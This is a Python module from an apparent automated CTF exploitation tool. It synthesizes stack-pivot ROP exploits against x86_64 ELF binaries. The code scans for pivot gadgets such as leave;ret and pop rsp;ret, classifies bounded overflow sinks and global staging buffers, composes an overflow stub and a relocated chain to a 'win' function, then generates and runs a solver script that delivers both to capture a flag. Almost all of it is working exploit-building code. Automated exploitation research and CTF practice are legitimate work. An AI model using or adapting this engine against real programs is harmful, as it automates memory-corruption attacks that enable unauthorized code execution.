"""Stack-pivot / multi-gadget chain synthesis.

A short bounded overflow cannot hold a full ROP chain next to the saved
return address, but it can still redirect execution: a pivot primitive
(leave; ret, pop rsp; ret, xchg rsp/rax forms, add rsp, N; ret) moves the
stack onto a writable staging region that a second sink fills (typically a
global/bss read, the "line crosser" family). This module:

- scans first-hit byte patterns like strat_rop_syscall for pivot
  primitives, plus add rsp, N forms kept as an N -> address map,
- classifies overflow-sink calls (bounded length vs unbounded, stack
  buffer vs rip-relative global buffer) for the pressure signal (the plain
  stack chain does not fit) and the delivery channel (a global read),
- composes the pivot stub and the relocated chain, and emits a stdlib
  solver script that delivers the chain blob first and the stub second.

Leaf module: stdlib only, plus strat_smc._phdrs and pie_leak.is_pie_bytes,
like the other autopwn strategies. Deferred this phase: relocated syscall
chains (only win chains are synthesized), PIE targets, remote runs, and
rw-tail-only staging with no delivery sink.
"""

from __future__ import annotations

import json
import logging
import re
import struct
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import (
    VULN_BOF,
    build_known_calls,
    find_win_functions,
    has_win_name,
    overflow_sites,
)
from triage_web.autopwn.pie_leak import is_pie_bytes
from triage_web.autopwn.runner import extract_flags, run_script, target_kind
from triage_web.autopwn.strat_smc import _phdrs
from triage_web.engine import Disassembler
from triage_web.loader import BinaryLoader

log = logging.getLogger(__name__)

STAGE_NAME = 0x40  # head of the staging blob kept free (rop_syscall CHAIN_OFF discipline)
STAGE_BLOB = 0x100  # rw-tail sizing requirement
SCAN_CAP = 64  # bounded scan: max add rsp occurrences per executable segment
_MAX_OFFSETS = 8  # stub offset sweep width
_MIN_BLOB = STAGE_NAME + 16  # staging must hold at least [ret, win]
_DEFAULT_PATTERN = r"flag\{[^}\n]{4,190}\}"
FNAMES = ("flag.txt", "flag", "/flag", "/flag.txt")

_PIVOT_PATTERNS = {
    "leave": b"\xc9\xc3",  # leave; ret
    "pop_rsp": b"\x5c\xc3",  # pop rsp; ret
    "xchg_rsp_rax": b"\x48\x94\xc3",  # xchg rsp, rax; ret
    "xchg_eax_esp": b"\x94\xc3",  # xchg eax, esp; ret (zero-extends: staging < 4 GiB)
}
_ADD_RSP_IMM8 = b"\x48\x83\xc4"  # add rsp, imm8 ; ret
_ADD_RSP_IMM32 = b"\x48\x81\xc4"  # add rsp, imm32 ; ret
_MODE_ORDER = ("leave", "pop_rsp", "xchg_rsp_rax", "xchg_eax_esp")
_STUB_EXTRA = {"leave": 8, "pop_rsp": 16, "xchg_rsp_rax": 24, "xchg_eax_esp": 24}
_CHAIN_PATTERNS = {
    "pop_rdi": b"\x5f\xc3",
    "pop_rsi": b"\x5e\xc3",
    "pop_rdx": b"\x5a\xc3",
    "pop_rax": b"\x58\xc3",
    "ret": b"\xc3",
}

# Buffer-argument and length-argument registers per bounded sink. Every
# other VULN_BOF name is unbounded and defeats the pressure gate.
_SINK_ARGS: dict[str, tuple[str, str | tuple[str, str]]] = {
    "read": ("rsi", "rdx"),
    "fgets": ("rdi", "rsi"),
    "fread": ("rdi", ("rsi", "rdx")),  # len = size * nmemb, bounded by either factor
    "memcpy": ("rdi", "rdx"),
}
_UNBOUNDED = VULN_BOF - {"read", "fread", "fgets"}
_SINK_NAMES = VULN_BOF | set(_SINK_ARGS)
_REG_ALIASES = {"rdi": "rdi", "edi": "rdi", "rsi": "rsi", "esi": "rsi", "rdx": "rdx", "edx": "rdx"}


@dataclass(frozen=True)
class SinkCall:
    kind: str  # "global" (rip-relative buffer), "stack", or "unknown" (no pressure signal)
    sink: str
    buf: int | None = None
    cap: int | None = None


@dataclass
class PivotProbe:
    pivots: dict[str, int] = field(default_factory=dict)
    add_rsp: dict[int, int] = field(default_factory=dict)
    chain: dict[str, int] = field(default_factory=dict)
    staging: int | None = None  # base address the blob is delivered to
    staging_src: str = ""  # "global_sink" (delivery known) or "rw_tail" (delivery unknown)
    is_pie: bool = False
    stack_cap: int | None = None  # min bounded stack-sink length; None = unbounded/unknown
    global_sink: tuple[int, int | None] | None = None  # (buffer address, delivery length)
    est_offset: int | None = None  # min est_offset_to_ret from analysis.overflow_sites


@dataclass
class PivotResult:
    ok: bool = False
    flag: str | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)
    script: str = ""
    mode: str = ""
    stub_hex: str = ""
    blob_hex: str = ""


def _exec_loads(phdrs: list[dict]) -> list[dict]:
    return [p for p in phdrs if p["type"] == 1 and p["flags"] & 1]


def scan_pivot_gadgets(raw: bytes) -> tuple[dict[str, int], dict[int, int]]:
    """(pivot primitives, add rsp N -> address) over executable segments.

    First-hit per pattern like strat_rop_syscall._scan_gadgets; the add rsp
    forms are occurrence-bounded to SCAN_CAP per segment and keep the first
    address per shift N (imm8 sign-extended negatives and N < 8 dropped).
    """
    pivots: dict[str, int] = {}
    add_rsp: dict[int, int] = {}
    for seg in _exec_loads(_phdrs(raw)):
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        for name, pat in _PIVOT_PATTERNS.items():
            if name not in pivots:
                idx = data.find(pat)
                if idx != -1:
                    pivots[name] = seg["vaddr"] + idx
        seen = 0
        pos = data.find(_ADD_RSP_IMM8)
        while pos != -1 and seen < SCAN_CAP:
            seen += 1
            end = pos + 4  # 3-byte head + imm8; tail byte must be ret
            if end < len(data) and data[end] == 0xC3:
                n = data[pos + 3]
                if 8 <= n < 0x80 and n not in add_rsp:
                    add_rsp[n] = seg["vaddr"] + pos
            pos = data.find(_ADD_RSP_IMM8, pos + 1)
        pos = data.find(_ADD_RSP_IMM32)
        while pos != -1 and seen < SCAN_CAP:
            seen += 1
            end = pos + 7
            if end + 1 <= len(data) and data[end] == 0xC3:
                n = int.from_bytes(data[pos + 3 : end], "little")
                if 8 <= n <= 0x1000 and n not in add_rsp:
                    add_rsp[n] = seg["vaddr"] + pos
            pos = data.find(_ADD_RSP_IMM32, pos + 1)
    return pivots, add_rsp


def scan_chain_gadgets(raw: bytes) -> dict[str, int]:
    """First-hit chain-builder gadgets; "ret" doubles as the slide filler."""
    out: dict[str, int] = {}
    for seg in _exec_loads(_phdrs(raw)):
        data = raw[seg["offset"] : seg["offset"] + seg["filesz"]]
        for name, pat in _CHAIN_PATTERNS.items():
            if name not in out:
                idx = data.find(pat)
                if idx != -1:
                    out[name] = seg["vaddr"] + idx
    return out


def rw_page_tail(phdrs: list[dict], need: int = STAGE_BLOB) -> int | None:
    """Generalized strat_rop_syscall._stage_page: RW segment page tail."""
    for seg in phdrs:
        if seg["type"] != 1 or not seg["flags"] & 2:
            continue
        end = seg["vaddr"] + seg["memsz"]
        page_end = (end + 0xFFF) & ~0xFFF
        if page_end - end >= need:
            return page_end - need
    return None


def relocated_blob(chain_addr: int, chain_qwords: list[int], name: bytes = b"") -> bytes:
    """Staging blob: STAGE_NAME head (name space, zeros for win chains) then
    the chain; execution enters at chain_addr = staging + STAGE_NAME."""
    head = name[: STAGE_NAME - 1].ljust(STAGE_NAME, b"\x00")
    return head + b"".join(v.to_bytes(8, "little") for v in chain_qwords)


def stub_bytes(mode: str, offset: int, pivot_addr: int, chain_addr: int, chain_gad: dict[str, int]) -> bytes | None:
    """Overflow tail that redirects execution onto the relocated chain.

    leave: retaddr slot = leave;ret, saved-rbp slot parks chain_addr - 8
    (leave does mov rsp, rbp; pop rbp; ret, so execution enters at [V + 8]).
    pop_rsp: retaddr slot = pop rsp; ret, next qword = chain_addr.
    xchg: pop rax; chain_addr; xchg rsp, rax; ret (requires a pop_rax gadget
    and a staging region below 4 GiB for the zero-extending 32-bit form).
    """
    if offset < 8:
        return None
    pad = b"A" * (offset - 8)

    def p64(v: int) -> bytes:
        return v.to_bytes(8, "little")

    if mode == "leave":
        return pad + p64(chain_addr - 8) + p64(pivot_addr)
    if mode == "pop_rsp":
        return pad + p64(0) + p64(pivot_addr) + p64(chain_addr)
    if mode in ("xchg_rsp_rax", "xchg_eax_esp"):
        rax = chain_gad.get("pop_rax")
        if rax is None or chain_addr >= 1 << 32:
            return None
        return pad + p64(0) + p64(rax) + p64(chain_addr) + p64(pivot_addr)
    return None


def add_rsp_tail(n: int, gadget_addr: int, chain_qwords: list[int]) -> bytes | None:
    """Stack-local continuation layout: retaddr slot holds add rsp, N; ret,
    then a ret-slide of N bytes, then the chain. The slide never leaves the
    overflow region, so this only extends usable chain space by N bytes."""
    if n < 8 or n % 8:
        return None
    p64 = lambda v: v.to_bytes(8, "little")  # noqa: E731
    return p64(gadget_addr) + p64(gadget_addr) * (n // 8) + b"".join(p64(v) for v in chain_qwords)


def pressure(read_cap: int | None, est_offset: int | None, need_qwords: int = 2) -> bool:
    """True when the plain stack chain (retaddr slot + need_qwords qwords)
    does not fit the sink's bounded length. None inputs mean unbounded or
    unknown and keep the gate off."""
    if read_cap is None or est_offset is None:
        return False
    return est_offset + 8 * need_qwords > read_cap


def classify_sink_calls(insns: list[dict], sinks: dict[int, str]) -> list[SinkCall]:
    """Classify sink calls in one disassembled body. Tracks the last value
    moved into rdi/rsi/rdx: immediates become lengths, rip-relative lea
    targets become global buffer addresses. Pure function over insns."""
    regs: dict[str, object] = {}
    out: list[SinkCall] = []
    for ins in insns:
        m = (ins.get("mnemonic") or "").strip()
        op = (ins.get("op_str") or "").strip()
        if m in ("mov", "lea") and "," in op:
            dst, src = op.split(",", 1)
            rd = _REG_ALIASES.get(dst.strip())
            if rd is None:
                continue
            src = src.strip()
            if m == "lea":
                mm = re.fullmatch(r"\[rip \+ (0x[0-9a-f]+)\]", src)
                if mm:
                    regs[rd] = ins["address"] + ins["size"] + int(mm.group(1), 16)
                else:
                    regs[rd] = None
            elif re.fullmatch(r"0x[0-9a-f]+", src):
                regs[rd] = int(src, 16)
            else:
                regs[rd] = None
        elif m == "call" and re.fullmatch(r"0x[0-9a-f]+", op):
            name = sinks.get(int(op, 16))
            if name is None:
                continue
            if name in _UNBOUNDED or name not in _SINK_ARGS:
                out.append(SinkCall("unknown", name))
                continue
            buf_reg, len_spec = _SINK_ARGS[name]
            buf = regs.get(buf_reg)
            cap = _len_arg(len_spec, regs)
            kind = "global" if isinstance(buf, int) else "stack"
            out.append(SinkCall(kind, name, buf if isinstance(buf, int) else None, cap))
    return out


def _len_arg(spec: str | tuple[str, str], regs: dict) -> int | None:
    if isinstance(spec, tuple):
        vals = [regs.get(r) for r in spec]
        if all(isinstance(v, int) and v > 0 for v in vals):
            return min(vals)  # size * nmemb is bounded by either factor
        return None
    v = regs.get(spec)
    return v if isinstance(v, int) and v > 0 else None


def _walk(ldr: BinaryLoader, disasm: Disassembler):
    """Yield (name, start, instructions) per function, first 0x800 bytes."""
    ordered = sorted(ldr.get_functions(), key=lambda t: t[1])
    for idx, (name, addr) in enumerate(ordered):
        end = ordered[idx + 1][1] if idx + 1 < len(ordered) else addr + 0x800
        code = ldr.read_vaddr(addr, min(end - addr, 0x800))
        if not code:
            continue
        try:
            yield name, addr, list(disasm.disassemble(code, addr))
        except Exception:  # a malformed body must not sink the scan
            log.debug("strat_pivot: disassembly failed for %s at %#x", name, addr)
            continue


def sink_recon(ldr: BinaryLoader, disasm: Disassembler) -> tuple[int | None, tuple[int, int | None] | None]:
    """(stack_cap, global_sink) over all function bodies.

    stack_cap is None (fail-closed) when an unbounded sink call exists or a
    stack sink has no tracked length. global_sink is the first rip-relative
    buffer a bounded sink writes into, preferring a known length: the
    delivery channel for the relocated chain.
    """
    sinks: dict[int, str] = {}
    for addr, name in build_known_calls(ldr).items():
        if name in _SINK_NAMES:
            sinks[addr] = name
    stack_caps: list[int] = []
    unbounded = False
    global_best: tuple[int, int | None] | None = None
    for _name, _addr, insns in _walk(ldr, disasm):
        for sc in classify_sink_calls(insns, sinks):
            if sc.kind == "global" and sc.buf is not None:
                if global_best is None or (global_best[1] is None and sc.cap is not None):
                    global_best = (sc.buf, sc.cap)
            elif sc.kind == "stack":
                if sc.cap is None:
                    unbounded = True
                else:
                    stack_caps.append(sc.cap)
            else:
                unbounded = True
    stack_cap = min(stack_caps) if stack_caps and not unbounded else None
    return stack_cap, global_best


def probe_pivot(path: str | Path) -> PivotProbe | None:
    """Registry-gate probe: pivot gadgets, staging, and the recon pair
    (pressure + delivery). None when the target is not an x86_64 ELF64
    with an executable segment."""
    try:
        raw = Path(path).read_bytes()
    except OSError:
        return None
    if raw[:4] != b"\x7fELF" or raw[4] != 2:
        return None
    if struct.unpack_from("<H", raw, 0x12)[0] != 62:
        return None
    phdrs = _phdrs(raw)
    if not _exec_loads(phdrs):
        return None
    probe = PivotProbe()
    probe.pivots, probe.add_rsp = scan_pivot_gadgets(raw)
    probe.chain = scan_chain_gadgets(raw)
    probe.is_pie = is_pie_bytes(raw)
    probe.staging = rw_page_tail(phdrs)
    probe.staging_src = "rw_tail"
    ldr = BinaryLoader(str(path))
    try:
        info = ldr.get_info()
        disasm = Disassembler(arch=info["arch"], bits=info["bits"])
        probe.stack_cap, glob = sink_recon(ldr, disasm)
        probe.global_sink = glob
        if glob is not None and (glob[1] is None or glob[1] >= _MIN_BLOB):
            # prefer the delivery channel over the anonymous rw tail
            probe.staging = glob[0]
            probe.staging_src = "global_sink"
        sites = overflow_sites(ldr, disasm, build_known_calls(ldr), info["bits"] == 64)
        ests = [s["est_offset_to_ret"] for s in sites if s.get("est_offset_to_ret")]
        probe.est_offset = min(ests) if ests else None
    except Exception:
        log.debug("strat_pivot: recon failed for %s", path, exc_info=True)
    finally:
        ldr.close()
    return probe


def offset_sweep(est: int, cap: int, extra: int, limit: int = _MAX_OFFSETS) -> list[int]:
    """Stub offsets around the recon estimate that still fit the sink cap."""
    base = max(8, est)
    out: list[int] = []
    for k in range(limit):
        off = base + 8 * k
        if off + extra > cap:
            break
        out.append(off)
    return out


def pick_modes(probe: PivotProbe, chain_addr: int, cap: int) -> dict[str, list[int]]:
    """Usable pivot modes -> the offsets whose stub fits the stack sink."""
    out: dict[str, list[int]] = {}
    for mode in _MODE_ORDER:
        if mode not in probe.pivots:
            continue
        if mode.startswith("xchg") and (probe.chain.get("pop_rax") is None or chain_addr >= 1 << 32):
            continue
        offs = offset_sweep(chain_est(probe), cap, _STUB_EXTRA[mode])
        if offs:
            out[mode] = offs
    return out


def chain_est(probe: PivotProbe) -> int:
    return probe.est_offset if probe.est_offset is not None else 8


def _pick_win(path: str) -> int | None:
    ldr = BinaryLoader(path)
    try:
        explicit = find_win_functions(ldr)
        if explicit:
            return int(explicit[0]["address"], 16)
        for name, addr in ldr.get_functions():
            if has_win_name(name):
                return addr
    finally:
        ldr.close()
    return None


_SCRIPT_HEAD = "import json, os, re, subprocess, sys, tempfile, time"

_SCRIPT_BODY = """
STAGE_NAME = 0x40


def p64(v):
    return v.to_bytes(8, "little")


def stub(mode, off):
    pad = b"A" * (off - 8)
    if mode == "leave":
        return pad + p64(CHAIN_ADDR - 8) + p64(GADGETS[mode])
    if mode == "pop_rsp":
        return pad + p64(0) + p64(GADGETS[mode]) + p64(CHAIN_ADDR)
    return pad + p64(0) + p64(GADGETS["pop_rax"]) + p64(CHAIN_ADDR) + p64(GADGETS[mode])


def attempt(stub_payload, blob):
    proc = subprocess.Popen(
        [EXE],
        stdin=subprocess.PIPE,
        stdout=open(OUT, "wb"),
        stderr=subprocess.STDOUT,
        cwd=WORK,
    )
    try:
        time.sleep(0.3)
        try:
            proc.stdin.write(blob)
            proc.stdin.flush()
        except OSError:
            pass
        time.sleep(0.3)
        try:
            proc.stdin.write(stub_payload)
            proc.stdin.flush()
            proc.stdin.close()
        except OSError:
            pass
        try:
            proc.wait(timeout=3.0)
        except subprocess.TimeoutExpired:
            pass
        try:
            proc.kill()
        except OSError:
            pass
        proc.wait()
        with open(OUT, "rb") as fh:
            return fh.read()
    finally:
        try:
            proc.kill()
        except OSError:
            pass


def run_all():
    if not os.access(EXE, os.X_OK):
        try:
            os.chmod(EXE, 0o755)
        except OSError:
            pass
    for off in OFFSETS:
        for blob_hex in BLOBS:
            for mode in MODES:
                if time.monotonic() > DEADLINE:
                    return None
                out = attempt(stub(mode, off), bytes.fromhex(blob_hex))
                text = out.decode("utf-8", "replace")
                if text:
                    sys.stdout.write(text)
                    sys.stdout.flush()
                hit = re.search(PATTERN, text)
                if hit:
                    return {"mode": mode, "offset": off, "flag": hit.group(0)}
    return None


hit = run_all()
if hit:
    sys.stdout.write("PV-HIT " + json.dumps(hit) + "\\n")
else:
    sys.stdout.write("PV-MISS\\n")
"""


def _build_script(
    exe: str,
    work: str,
    pattern: str,
    chain_addr: int,
    gad: dict[str, int],
    modes: list[str],
    offsets: list[int],
    blobs: list[bytes],
    budget: float,
) -> str:
    head = [
        _SCRIPT_HEAD,
        f"EXE = {exe!r}",
        f"WORK = {work!r}",
        f"PATTERN = {pattern!r}",
        f"CHAIN_ADDR = {chain_addr:#x}",
        f"GADGETS = { {k: gad[k] for k in sorted(gad)}!r}",
        f"MODES = {modes!r}",
        f"OFFSETS = {offsets!r}",
        f"BLOBS = {[b.hex() for b in blobs]!r}",
        "OUT = tempfile.NamedTemporaryFile(prefix='pvout_', suffix='.bin', delete=False).name",
        f"DEADLINE = time.monotonic() + {max(5.0, budget - 10.0):.1f}",
    ]
    return "\n".join(head) + "\n" + _SCRIPT_BODY


def solve_pivot(path: str, *, flag_pattern: str | None = None, timeout: float = 90.0) -> PivotResult:
    """Local-only stack-pivot solve: recon, compose stub + relocated win
    chain, emit a stdlib script (blob first, stub second), run it."""
    res = PivotResult()
    if target_kind(path) != "elf":
        res.reason = "not an ELF target"
        return res
    probe = probe_pivot(path)
    if probe is None:
        res.reason = "not a 64-bit x86_64 ELF with an executable segment"
        return res
    res.log.append(
        "pivots: " + (", ".join(f"{k}@{v:#x}" for k, v in sorted(probe.pivots.items(), key=lambda kv: kv[1])) or "none")
    )
    if probe.is_pie:
        res.reason = "PIE target: pivot and staging addresses need a base leak first"
        return res
    if not probe.pivots:
        res.reason = "no pivot primitive (leave;ret / pop rsp;ret / xchg ;ret) in the executable segment"
        return res
    if probe.staging is None or probe.staging_src != "global_sink" or probe.global_sink is None:
        res.reason = "no staging buffer with a delivery sink (a bounded global read at a known address)"
        return res
    win = _pick_win(path)
    if win is None:
        res.reason = "no win function to relocate"
        return res
    stack_cap = probe.stack_cap
    est = chain_est(probe)
    if not pressure(stack_cap, est):
        res.reason = f"no overflow-space pressure (cap={stack_cap}, ret offset={est}): plain stack strategies apply"
        return res
    assert stack_cap is not None
    chain_addr = probe.staging + STAGE_NAME
    gcap = probe.global_sink[1]
    modes = pick_modes(probe, chain_addr, stack_cap)
    if not modes:
        res.reason = (
            f"even the tightest pivot stub needs ret offset + 8 bytes ({est + 8} total), "
            f"the stack sink holds {stack_cap}"
        )
        return res
    mode_names = list(modes)
    offs = modes[mode_names[0]]
    ret_g = probe.chain.get("ret")
    variants = [[ret_g, win], [win]] if ret_g is not None and ret_g != win else [[win]]
    blobs = [relocated_blob(chain_addr, q) for q in variants]
    gad = dict(probe.pivots)
    if probe.chain.get("pop_rax") is not None:
        gad["pop_rax"] = probe.chain["pop_rax"]
    res.log.append(
        f"modes={mode_names} offsets={offs} chain@{chain_addr:#x} staging={probe.staging:#x} "
        f"(global sink cap={gcap}) win@{win:#x}"
    )
    res.mode = mode_names[0]
    res.stub_hex = stub_bytes(res.mode, offs[0], probe.pivots[res.mode], chain_addr, gad).hex()
    res.blob_hex = blobs[0].hex()

    pattern = flag_pattern or _DEFAULT_PATTERN
    staged_dir = None
    proc = None
    try:
        from triage_web.autopwn.runner import stage_dummy_flag

        if not any((Path(path).parent / n).exists() for n in FNAMES):
            staged_dir = stage_dummy_flag(path, force=True)
            if staged_dir is not None:
                path = str(staged_dir / Path(path).name)
        exe = str(path)
        work = str(Path(path).resolve().parent)
        res.script = _build_script(exe, work, pattern, chain_addr, gad, mode_names, offs, blobs, timeout)
        proc = run_script(res.script, timeout=timeout)
    finally:
        if staged_dir is not None:
            from triage_web import tmpstore as _ts

            _ts.discard(staged_dir)
    out = proc.stdout + proc.stderr
    flags = extract_flags(out, flag_pattern)
    hits = [ln for ln in out.decode("utf-8", "replace").splitlines() if ln.startswith("PV-HIT ")]
    if flags:
        res.ok = True
        res.flag = flags[0]
        if hits:
            meta = json.loads(hits[-1][7:])
            res.mode = meta.get("mode", res.mode)
        return res
    tail = out.decode("utf-8", "replace")[-300:]
    if proc.timed_out:
        res.reason = f"local solve timed out after {timeout:.0f}s; output tail: {tail!r}"
    elif not proc.runnable:
        res.reason = f"solver script could not run: {proc.text[:200]}"
    else:
        res.reason = (
            "exhausted offset/variant/mode combos locally with no flag; "
            "the stub or the two-read delivery may not match the program loop"
        )
    return res
